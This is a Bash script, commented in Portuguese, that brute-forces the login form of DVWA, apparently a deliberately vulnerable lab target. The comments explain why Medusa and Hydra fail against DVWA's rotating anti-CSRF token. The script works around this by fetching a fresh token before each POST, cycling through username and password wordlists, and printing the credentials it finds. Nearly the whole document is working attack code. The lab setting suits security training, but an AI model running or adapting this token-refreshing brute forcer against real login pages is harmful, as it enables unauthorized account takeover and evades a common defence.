#!/bin/bash
# Forca bruta no formulario de login do DVWA (alvo-dvwa/login.php), nivel de seguranca "low".
#
# Por que nao foi so "medusa -M web-form": o Medusa manda sempre o MESMO valor fixo de
# user_token (token anti-CSRF) em FORM-DATA. O DVWA troca o token a cada POST (sucesso ou
# falha), entao a segunda tentativa em diante e sempre rejeitada com "CSRF token is
# incorrect", antes mesmo de checar usuario e senha (testado em testar_falha_dvwa.sh).
# Hydra, com o modulo http-post-form, tem a mesma limitacao: nenhum dos dois busca um
# token novo antes de cada tentativa. Este script resolve isso: para cada combinacao,
# busca a pagina de login (token novo), depois envia o POST com esse token.
#
# Uso: bash bruteforce_dvwa.sh usuarios.txt senhas.txt
set -u
ALVO="http://alvo-dvwa/login.php"
JAR=/tmp/dvwa_bruteforce_cookies.txt
USUARIOS="$1"
SENHAS="$2"
TOTAL=0
ENCONTRADAS=0

while IFS= read -r USUARIO; do
  [ -z "$USUARIO" ] && continue
  while IFS= read -r SENHA; do
    [ -z "$SENHA" ] && continue
    TOTAL=$((TOTAL + 1))
    PAGINA=$(curl -s -c "$JAR" "$ALVO")
    TOKEN=$(echo "$PAGINA" | grep -oP "user_token' value='\K[0-9a-f]+")
    RESPOSTA=$(curl -s -L -b "$JAR" -c "$JAR" \
      -d "username=$USUARIO&password=$SENHA&Login=Login&user_token=$TOKEN" "$ALVO")
    if echo "$RESPOSTA" | grep -qi "logout.php"; then
      echo "ENCONTRADO: usuario=$USUARIO senha=$SENHA"
      ENCONTRADAS=$((ENCONTRADAS + 1))
    else
      echo "tentativa $TOTAL: usuario=$USUARIO senha=$SENHA -> falhou"
    fi
  done < "$SENHAS"
done < "$USUARIOS"

echo "----"
echo "tentativas=$TOTAL credenciais_encontradas=$ENCONTRADAS"
